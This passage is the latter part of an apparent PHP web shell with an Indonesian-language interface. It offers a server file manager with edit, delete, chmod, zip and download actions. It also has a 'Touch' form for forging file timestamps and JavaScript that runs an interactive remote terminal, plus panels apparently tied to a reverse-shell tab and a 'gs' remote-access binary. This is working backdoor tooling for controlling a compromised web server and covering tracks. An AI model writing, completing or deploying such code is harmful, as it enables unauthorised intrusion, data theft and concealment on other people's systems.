                    <div class="muted" style="margin-bottom:4px;">Waktu (Format: YYYY-MM-DD HH:MM:SS):</div>
                    <input type="text" name="touch_time" value="<?php echo h($target_mtime); ?>" placeholder="(mis: 2024-05-20 14:30:00)" required>
                </div>
                <input type="submit" class="btn btn-green" value="Simpan Timestamp">
            <?php endif; ?>

            <a class="btn" href="?path=<?php echo urlencode(dirname($target_file)); ?>">Batal / Back</a>
        </form>
    </div>

<?php } else { ?>
    <div class="box">
        <div class="name">Directory List</div>
        <div style="margin-top:10px;">
            <form method="post" id="batchForm" autocomplete="off">
                <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
                <div id="batchActionBar" style="display:none; margin-bottom:10px; gap:8px; align-items:center; flex-wrap:wrap; background:#1b2330; padding:10px; border-radius:8px; border:1px solid #3a4f6e;">
                    <span style="font-weight:bold; color:#fff;">Batch Action:</span>
                    <input type="text" name="batch_mode" placeholder="(mis: 0755)" style="width:100px;">
                    <button type="submit" name="batch_action" value="delete" class="btn btn-red" onclick="return confirm('Hapus semua file terpilih?');">Delete Selected</button>
                    <button type="submit" name="batch_action" value="chmod" class="btn btn-yellow">Chmod Selected</button>
                    <button type="submit" name="batch_action" value="zip" class="btn btn-blue">Download ZIP</button>
                </div>
                <div style="overflow-x: auto; margin-top:10px;">
                <table class="fm-table">
                    <tr>
                        <th class="col-check"><input type="checkbox" id="selectAll" onclick="toggleAll(this)"></th>
                        <th class="col-name">Name</th>
                        <th class="col-small">Type</th>
                        <th class="col-small">Size</th>
                        <th class="col-med">Modified</th>
                        <th class="col-small">Perm</th>
                        <th class="col-small">Owner</th>
                        <th class="col-small">Group</th>
                        <th class="col-actions">Quick Actions</th>
                    </tr>
                    <?php
                    $CAP = 2000;
                    $items = array();
                    $more  = 0;
                    $dh = @opendir($cwd_real);
                    if ($dh !== false) {
                        while (($f = @readdir($dh)) !== false) {
                            if ($f === '.' || $f === '..') continue;
                            if (count($items) < $CAP) { $items[] = $f; } else { $more++; }
                        }
                        @closedir($dh);
                    }
                    $n = 0;
                    if (count($items) > 0) {
                        $dirs = array(); $files = array();
                        foreach ($items as $item) {
                            $full = $cwd_real . '/' . $item;
                            if (@is_dir($full)) { $dirs[] = $item; } else { $files[] = $item; }
                        }
                        sort($dirs, SORT_NATURAL | SORT_FLAG_CASE); sort($files, SORT_NATURAL | SORT_FLAG_CASE);
                        $sorted = array_merge($dirs, $files);
                        foreach ($sorted as $item) {
                            $full = $cwd_real . '/' . $item;
                            $is_dir = @is_dir($full);
                            $mtime = @filemtime($full);
                            $modified = $mtime ? gmdate('Y-m-d H:i:s', $mtime) : '-';
                            $perm_text = perms_string($full);
                            $perm_class = @is_writable($full) ? 'perm-green' : 'perm-white';
                            $item_size = $is_dir ? '-' : format_size(@filesize($full));
                            $item_perm = perms($full);
                            $item_owner = fowner_name($full);
                            $item_group = fgroup_name($full);
                            $n++;
                    ?>
                    <tr>
                        <td style="text-align:center;"><input type="checkbox" name="batch_files[]" value="<?php echo h($item); ?>" class="chkbox" onchange="toggleActionBar()"></td>
                        <td>
                            <?php if ($is_dir) { ?>
                                <span class="dir">[DIR]</span>
                                <a class="dir" href="?path=<?php echo urlencode($full); ?>"><?php echo h($item); ?></a>
                            <?php } else { ?>
                                <span class="file">[FILE]</span>
                                <span class="hoverbox">
                                    <span class="name"><?php echo h($item); ?></span>
                                    <span class="previewbox">
                                        <?php if (is_image_file($full)) { ?>
                                            <img src="?img=<?php echo urlencode($full); ?>" alt="">
                                        <?php } ?>
                                        <div class="miniinfo">
                                            <div class="row"><b>Name:</b> <?php echo h($item); ?></div>
                                            <div class="row"><b>Ext:</b> <?php echo h(file_ext($full)); ?></div>
                                            <div class="row"><b>Size:</b> <?php echo h($item_size); ?></div>
                                            <div class="row"><b>Modified:</b> <?php echo h($modified); ?></div>
                                            <div class="row"><b>Perm:</b> <?php echo h($item_perm); ?></div>
                                            <div class="row"><b>Owner:</b> <?php echo h($item_owner); ?></div>
                                            <div class="row"><b>Group:</b> <?php echo h($item_group); ?></div>
                                            <div class="row"><b>Path:</b> <?php echo h($full); ?></div>
                                        </div>
                                    </span>
                                </span>
                            <?php } ?>
                        </td>
                        <td><?php echo $is_dir ? 'DIR' : 'FILE'; ?></td>
                        <td><?php echo $is_dir ? '-' : h(format_size(@filesize($full))); ?></td>
                        <td><?php echo h($modified); ?></td>
                        <td><span class="<?php echo $perm_class; ?>"><?php echo h($perm_text); ?></span></td>
                        <td style="font-size:11px;"><?php echo h($item_owner); ?></td>
                        <td style="font-size:11px;"><?php echo h($item_group); ?></td>
                        <td class="quick">
                            <?php if (!$is_dir) { ?>
                                <a class="btn" href="?view=<?php echo urlencode($full); ?>">View</a>
                                <a class="btn btn-green" href="?edit=<?php echo urlencode($full); ?>">Edit</a>
                                <a class="btn btn-yellow" href="?download=<?php echo urlencode($full); ?>">Download</a>
                                <?php if (strtolower(substr(strrchr($item, '.'), 1)) === 'zip') { ?>
                                <button type="button" class="btn btn-blue" onclick="confirmUnzip('<?php echo h(addslashes($cwd_real)); ?>', '<?php echo h(addslashes($full)); ?>')" style="padding:2px 6px;font-size:10px;">Unzip</button>
                                <?php } ?>
                            <?php } else { ?>
                                                                <a class="btn" href="?path=<?php echo urlencode($full); ?>">Open</a>
                                <button type="button" class="btn btn-blue" onclick="confirmZipFolder('<?php echo h(addslashes($cwd_real)); ?>', '<?php echo h(addslashes($full)); ?>')" style="padding:2px 6px;font-size:10px;">ZIP</button>
                            <?php } ?>
                            <a class="btn" href="?action_page=rename&target=<?php echo urlencode($full); ?>" style="background:#1f2d40;border-color:#3a4f6e;">Rename</a>
                            <a class="btn" href="?action_page=chmod&target=<?php echo urlencode($full); ?>" style="background:#1f2d40;border-color:#3a4f6e;">Chmod</a>
                            <a class="btn" href="?action_page=touch&target=<?php echo urlencode($full); ?>" style="background:#1f2d40;border-color:#3a4f6e;">Touch</a>
                            <button type="button" class="btn btn-red"
    onclick="if(confirm('Yakin hapus <?php echo h(addslashes($item)); ?>?')){location.href='?path=<?php echo urlencode($cwd_real); ?>&delete_path=<?php echo urlencode($full); ?>';}"
    style="padding:2px 6px;font-size:10px;">Delete</button>
                        </td>
                    </tr>
                    <?php
                        }
                    }
                    if ($n == 0) { echo '<tr><td colspan="9">Folder kosong</td></tr>'; }
                    if ($more > 0) { echo '<tr><td colspan="9" style="background:#3a341f;color:#ffd28a;font-weight:bold;">Nampilin ' . $n . ' dari total ' . ($n + $more) . ' entri.</td></tr>'; }
                    ?>
                </table>
                </div>
            </form>
            <form method="post" id="zipFolderForm" style="display:none;">
                <input type="hidden" name="action" value="zip_folder">
                <input type="hidden" name="path" id="zipPath" value="">
                <input type="hidden" name="target" id="zipTarget" value="">
            </form>
            <form method="post" id="unzipForm" style="display:none;">
                <input type="hidden" name="action" value="unzip_file">
                <input type="hidden" name="path" id="unzipPath" value="">
                <input type="hidden" name="target" id="unzipTarget" value="">
            </form>
            <form method="post" id="delForm" style="display:none;">
                <input type="hidden" name="action" value="delete">
                <input type="hidden" name="path" id="delPath" value="">
                <input type="hidden" name="target" id="delTarget" value="">
            </form>
        </div>
    </div>
<?php } ?>
</div>
<script>
function setCmd(cmd) { document.getElementById('cmd').value = cmd; }
function rctCopy(id) {
    var e = document.getElementById(id);
    if (!e) return;
    e.select(); e.setSelectionRange(0, 99999);
    try { document.execCommand('copy'); } catch (x) {}
}
function rctPoll() {
    var out = document.getElementById('rct-out');
    var st  = document.getElementById('rct-status');
    if (!out) return;
    var x = new XMLHttpRequest();
    x.open('GET', '?shell_poll=1&_=' + (+new Date()), true);
    x.onreadystatechange = function() {
        if (x.readyState === 4) {
            if (x.status === 200) { out.textContent = x.responseText; st.textContent = x.responseText.indexOf('[alive] yes') > -1 ? 'running' : 'stopped'; }
            else { out.textContent = 'poll error: HTTP ' + x.status; }
        }
    };
    x.send(null);
}
function gsPoll() {
    var out = document.getElementById('gs-out');
    var st  = document.getElementById('gs-status');
    var cmd = document.getElementById('gs-cmd');
    if (!out) return;
    var x = new XMLHttpRequest();
    x.open('GET', '?gs_poll=1&_=' + (+new Date()), true);
    x.onreadystatechange = function() {
        if (x.readyState === 4) {
            if (x.status === 200) {
                var t = x.responseText; out.textContent = t;
                var a = t.indexOf('[alive] yes') > -1; var b = t.indexOf('[binary] present') > -1;
                st.textContent = !b ? 'no binary' : (a ? 'running' : 'stopped');
                var m = t.match(/\[command\]\s*(.+)/); if (m && cmd) cmd.value = m[1].trim();
            } else { out.textContent = 'poll error: HTTP ' + x.status; }
        }
    };
    x.send(null);
}
function copyGsCmd() {
    var e = document.getElementById('gs-cmd');
    if (!e || !e.value) return;
    e.select(); e.setSelectionRange(0, 99999);
    try { document.execCommand('copy'); } catch (x) {}
    if (navigator.clipboard) navigator.clipboard.writeText(e.value).catch(function(){});
}
function fmtSize(s) {
    if (!s || isNaN(s)) return '-';
    if (s >= 1073741824) return (s/1073741824).toFixed(2) + ' GB';
    if (s >= 1048576)    return (s/1048576).toFixed(2) + ' MB';
    if (s >= 1024)       return (s/1024).toFixed(2) + ' KB';
    return s + ' B';
}
function statPoll() {
    var x = new XMLHttpRequest();
    x.open('GET', '?stats=1&_=' + (+new Date()), true);
    x.onreadystatechange = function() {
        if (x.readyState !== 4 || x.status !== 200) return;
        var d; try { d = JSON.parse(x.responseText); } catch(e) { return; }
        var up = document.getElementById('stat-uptime'); if (up) up.textContent = d.uptime_h;
        var ram = document.getElementById('stat-ram'); if (ram) ram.textContent = fmtSize(d.mem_avail * 1024);
        var ramt = document.getElementById('stat-ram-total'); if (ramt) ramt.textContent = fmtSize(d.mem_total * 1024);
        var ramp = document.getElementById('stat-ram-pct');
        if (ramp) { ramp.textContent = '(' + d.mem_pct + '% used)'; ramp.style.color = d.mem_pct > 90 ? '#ff7b72' : (d.mem_pct > 70 ? '#e3b341' : '#8e99ab'); }
        var dsk = document.getElementById('stat-disk'); if (dsk) dsk.textContent = fmtSize(d.disk_free);
        var dskt = document.getElementById('stat-disk-total'); if (dskt) dskt.textContent = fmtSize(d.disk_total);
        var dskp = document.getElementById('stat-disk-pct');
        if (dskp) { dskp.textContent = '(' + d.disk_pct + '% used)'; dskp.style.color = d.disk_pct > 90 ? '#ff7b72' : (d.disk_pct > 70 ? '#e3b341' : '#8e99ab'); }
        var ld = document.getElementById('stat-load'); if (ld) ld.textContent = d.load;
    };
    x.send(null);
}
document.addEventListener('DOMContentLoaded', function() {
    toggleActionBar();
});
function toggleAll(source) {
    var checkboxes = document.querySelectorAll('.chkbox');
    for (var i = 0; i < checkboxes.length; i++) {
        checkboxes[i].checked = source.checked;
    }
    toggleActionBar();
}
function widCopyFallback(text) {
    var ta = document.createElement('textarea');
    ta.value = text;
    ta.style.position = 'fixed'; ta.style.opacity = '0';
    document.body.appendChild(ta); ta.select();
    try { document.execCommand('copy'); } catch (e) {}
    document.body.removeChild(ta);
}
function widCopyText(btn, text, label) {
    var finish = function () {
        var oldLabel = btn.textContent;
        btn.textContent = label;
        setTimeout(function () { btn.textContent = oldLabel; }, 1200);
    };
    if (navigator.clipboard && window.isSecureContext) {
        navigator.clipboard.writeText(text).then(finish, function () { widCopyFallback(text); finish(); });
    } else { widCopyFallback(text); finish(); }
}
function toggleActionBar() {
    var bar = document.getElementById('batchActionBar');
    if (!bar) return;
    var checked = document.querySelectorAll('.chkbox:checked').length;
    if (checked > 0) {
        bar.style.display = 'flex';
    } else {
        bar.style.display = 'none';
    }
}
function confirmDelete(path, target) {
    if (!confirm('Yakin hapus ' + target + '?')) return;
    document.getElementById('delPath').value = path;
    document.getElementById('delTarget').value = target;
    document.getElementById('delForm').submit();
}
function confirmZipFolder(path, target) {
    if (!confirm('Download folder ' + target + ' sebagai ZIP?')) return;
    document.getElementById('zipPath').value = path;
    document.getElementById('zipTarget').value = target;
    document.getElementById('zipFolderForm').submit();
}
function confirmUnzip(path, target) {
    if (!confirm('Extract ' + target + ' ke folder baru di sampingnya?')) return;
    document.getElementById('unzipPath').value = path;
    document.getElementById('unzipTarget').value = target;
    document.getElementById('unzipForm').submit();
}
var ptOn = false, ptGen = 0, ptOff = 0, ptLines = [''], ptRow = 0, ptCol = 0, ptDec = null, ptHist = [], ptHistPos = 0, ptPending = null, ptCwd = '', ptMode = '';
function ptSetStatus(t) { var e = document.getElementById('pt-status'); if (e) e.textContent = t; }
function ptFocus() { var i = document.getElementById('pt-in'); if (i) { try { i.focus(); } catch (e) {} } }
function ptApi(action, params, cb) {
    var body = '';
    if (params) {
        for (var k in params) {
            if (params.hasOwnProperty(k)) {
                if (body !== '') body += '&';
                body += encodeURIComponent(k) + '=' + encodeURIComponent(params[k]);
            }
        }
    }
    var x = new XMLHttpRequest();
    x.open('POST', '?putty=' + action + '&_=' + (+new Date()), true);
    x.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
    x.onreadystatechange = function() {
        if (x.readyState !== 4) return;
        var d = null;
        try { d = JSON.parse(x.responseText); } catch (e) { d = { ok: false, error: 'HTTP ' + x.status }; }
        cb(d);
    };
    x.send(body);
}
function ptDecode(b64, dec, final) {
    var bin = atob(b64), n = bin.length, i, bytes, s;
    if (typeof Uint8Array !== 'undefined') {
        bytes = new Uint8Array(n);
        for (i = 0; i < n; i++) bytes[i] = bin.charCodeAt(i);
        if (dec) { try { return dec.decode(bytes, { stream: !final }); } catch (e) {} }
    }
    s = '';
    for (i = 0; i < n; i++) s += '%' + ('0' + bin.charCodeAt(i).toString(16)).slice(-2);
    try { return decodeURIComponent(s); } catch (e2) { return bin; }
}
function ptRenderChar(ch) {
    var arr = (ptLines[ptRow] || '').split('');
    while (arr.length <= ptCol) arr.push(' ');
    arr[ptCol] = ch;
    ptLines[ptRow] = arr.join('');
    ptCol++;
}
function ptWrite(raw) {
    var s = String(raw);
    s = s.replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, '');
    s = s.replace(/\x1b\[[0-9;?]*[ -\/]*[@-~]/g, '');
    s = s.replace(/\x1b[()][0-9A-Za-z]/g, '');
    s = s.replace(/\x1b[=>78DEHM]/g, '');
    s = s.replace(/Script (?:started|done)[^\n]*\n?/g, '');
    for (var i = 0; i < s.length; i++) {
        var ch = s.charAt(i);
        if (ch === '\r') { ptCol = 0; continue; }
        if (ch === '\n') { ptRow++; if (ptRow >= ptLines.length) ptLines.push(''); ptCol = 0; continue; }
        if (ch === '\b') { if (ptCol > 0) ptCol--; continue; }
        if (ch === '\t') { var add = 8 - (ptCol % 8); for (var k = 0; k < add; k++) ptRenderChar(' '); continue; }
        if (ch.charCodeAt(0) < 32) continue;
        ptRenderChar(ch);
    }
    if (ptLines.length > 2000) { ptLines.splice(0, ptLines.length - 2000); ptRow = ptLines.length - 1; }
    var out = document.getElementById('pt-out');
    if (out) { out.textContent = ptLines.join('\n'); out.scrollTop = out.scrollHeight; }
}
function ptStart() {
    var lbl = document.getElementById('pt-cwd-lbl');
    var cwd = ptCwd || (lbl ? lbl.textContent : '');
    ptSetStatus('starting...');
    ptApi('start', { cwd: cwd }, function(d) {
        if (!d || !d.ok) { ptSetStatus('start failed' + (d && d.error ? ': ' + d.error : '')); ptPending = null; return; }
        ptOn = true; ptGen++; ptOff = 0; ptLines = ['']; ptRow = 0; ptCol = 0; ptHistPos = ptHist.length;
        ptMode = d.mode || '';
        if (d.cwd) ptCwd = d.cwd;
        try { ptDec = (typeof TextDecoder !== 'undefined') ? new TextDecoder('utf-8') : null; } catch (e) { ptDec = null; }
        var out = document.getElementById('pt-out'); if (out) out.textContent = '';
        ptSetStatus('running · pid ' + d.pid + ' · ' + d.mode + (d.python ? ' (' + d.python + ')' : ''));
        ptPollLoop(ptGen);
        ptFocus();
        var g0 = ptGen;
        setTimeout(function() {
            if (ptOn && g0 === ptGen && ptPending !== null) { var p = ptPending; ptPending = null; ptNotifySend(p + '\r'); }
        }, 800);
    });
}
function ptPollLoop(gen) {
    if (!ptOn || gen !== ptGen) return;
    ptApi('poll', { off: ptOff }, function(d) {
        if (!ptOn || gen !== ptGen) return;
        if (!d || !d.ok) { ptSetStatus('poll error'); return; }
        if (d.off > ptOff) ptOff = d.off;
        if (d.data_b64) ptWrite(ptDecode(d.data_b64, ptDec, false));
        if (ptPending !== null && ptOff > 0) { var p0 = ptPending; ptPending = null; ptNotifySend(p0 + '\r'); }
        if (d.more) { setTimeout(function () { ptPollLoop(gen); }, 30); return; }
        if (!d.alive) {
            ptApi('poll', { off: ptOff }, function(t) {
                if (ptOn && gen === ptGen && t && t.ok) {
                    if (t.off >= ptOff) ptOff = t.off;
                    if (t.data_b64) ptWrite(ptDecode(t.data_b64, ptDec, true));
                }
                if (gen === ptGen) { ptOn = false; ptSetStatus('stopped (shell exited)'); }
            });
            return;
        }
        setTimeout(function () { ptPollLoop(gen); }, 150);
    });
}
function ptStop() {
    ptGen++; ptOn = false;
    ptApi('stop', null, function() { ptSetStatus('stopped'); });
}
function ptClear() {
    ptLines = ['']; ptRow = 0; ptCol = 0;
    var out = document.getElementById('pt-out'); if (out) out.textContent = '';
}
function ptNotifySend(data) {
    if (!ptOn) { ptSetStatus('belum start'); return; }
    if (ptMode === 'script') {
        if (data === '\x03') ptWrite('^C\n');
        else ptWrite(data.replace(/\r/g, '\n'));
    }
    ptApi('send', { data: data }, function(d) {
        if (!d || !d.ok) ptSetStatus('send failed');
    });
}
function ptSendLine() {
    var inp = document.getElementById('pt-in');
    if (!inp) return;
    var v = inp.value;
    inp.value = '';
    if (v !== '') {
        ptHist.push(v);
        if (ptHist.length > 200) ptHist.shift();
        ptHistPos = ptHist.length;
    }
    if (!ptOn) { ptPending = v; ptStart(); return; }
    ptNotifySend(v + '\r');
}
function ptCtrlC() { ptNotifySend('\x03'); }
function ptKey(ev) {
    ev = ev || window.event;
    var inp = ev.target || ev.srcElement;
    if (ev.keyCode === 13) { if (ev.preventDefault) ev.preventDefault(); ptSendLine(); return false; }
    if (!inp || inp.id !== 'pt-in') return true;
    if (ev.keyCode === 38) {
        if (ptHistPos > 0) { ptHistPos--; inp.value = ptHist[ptHistPos]; }
        if (ev.preventDefault) ev.preventDefault();
        return false;
    }
    if (ev.keyCode === 40) {
        if (ptHistPos < ptHist.length - 1) { ptHistPos++; inp.value = ptHist[ptHistPos]; }
        else { ptHistPos = ptHist.length; inp.value = ''; }
        if (ev.preventDefault) ev.preventDefault();
        return false;
    }
    return true;
}
function ptInit() {
    ptApi('status', null, function(d) {
        if (!d || !d.ok) return;
        if (d.cwd) ptCwd = d.cwd;
        if (d.mode) ptMode = d.mode;
        ptSetStatus(d.alive ? ('running · pid ' + d.pid + ' · ' + d.mode) : 'idle');
    });
    ptFocus();
}
statPoll(); setInterval(statPoll, 1500);
<?php if ($tab === 'putty'): ?>ptInit();<?php endif; ?>
<?php if ($tab === 'gs'): ?>gsPoll(); setInterval(gsPoll, 3000);<?php endif; ?>
<?php if ($tab === 'shell'): ?>rctPoll(); setInterval(rctPoll, 3000);<?php endif; ?>
</script>
<script src="https://cdn.jsdelivr.net/npm/gsap@3.12.5/dist/gsap.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/gsap@3.12.5/dist/ScrollTrigger.min.js"></script>
<script src="https://cdn.jsdelivr.net/npm/lenis@1.1.14/dist/lenis.min.js"></script>
<script>
(function(){
    var lenis = null;
    if (window.Lenis) {
        lenis = new Lenis({
            duration: 1.1,
            smoothWheel: true,
            prevent: function (node) {
                if (!node || !node.tagName) return false;
                var tag = node.tagName.toUpperCase();
                if (tag === 'TEXTAREA' || tag === 'SELECT' || tag === 'INPUT' || tag === 'PRE' || tag === 'CODE') return true;
                if (node.closest && node.closest('[data-lenis-prevent], .out, .mail-log, .previewbox')) return true;
                return false;
            }
        });
        if (window.ScrollTrigger) lenis.on('scroll', ScrollTrigger.update);
        function raf(time) { lenis.raf(time); requestAnimationFrame(raf); }
        requestAnimationFrame(raf);
    }
    if (window.gsap) {
        if (window.ScrollTrigger) gsap.registerPlugin(ScrollTrigger);
        var introDone = false;
        try { introDone = !!sessionStorage.getItem('ojbsIntro'); sessionStorage.setItem('ojbsIntro', '1'); } catch (e) { introDone = true; }
        if (!introDone) gsap.from('.box', { y: 14, opacity: 0, duration: 0.45, ease: 'power2.out', stagger: 0.04, clearProps: 'transform' });
    }
})();
</script>
</body>
</html>
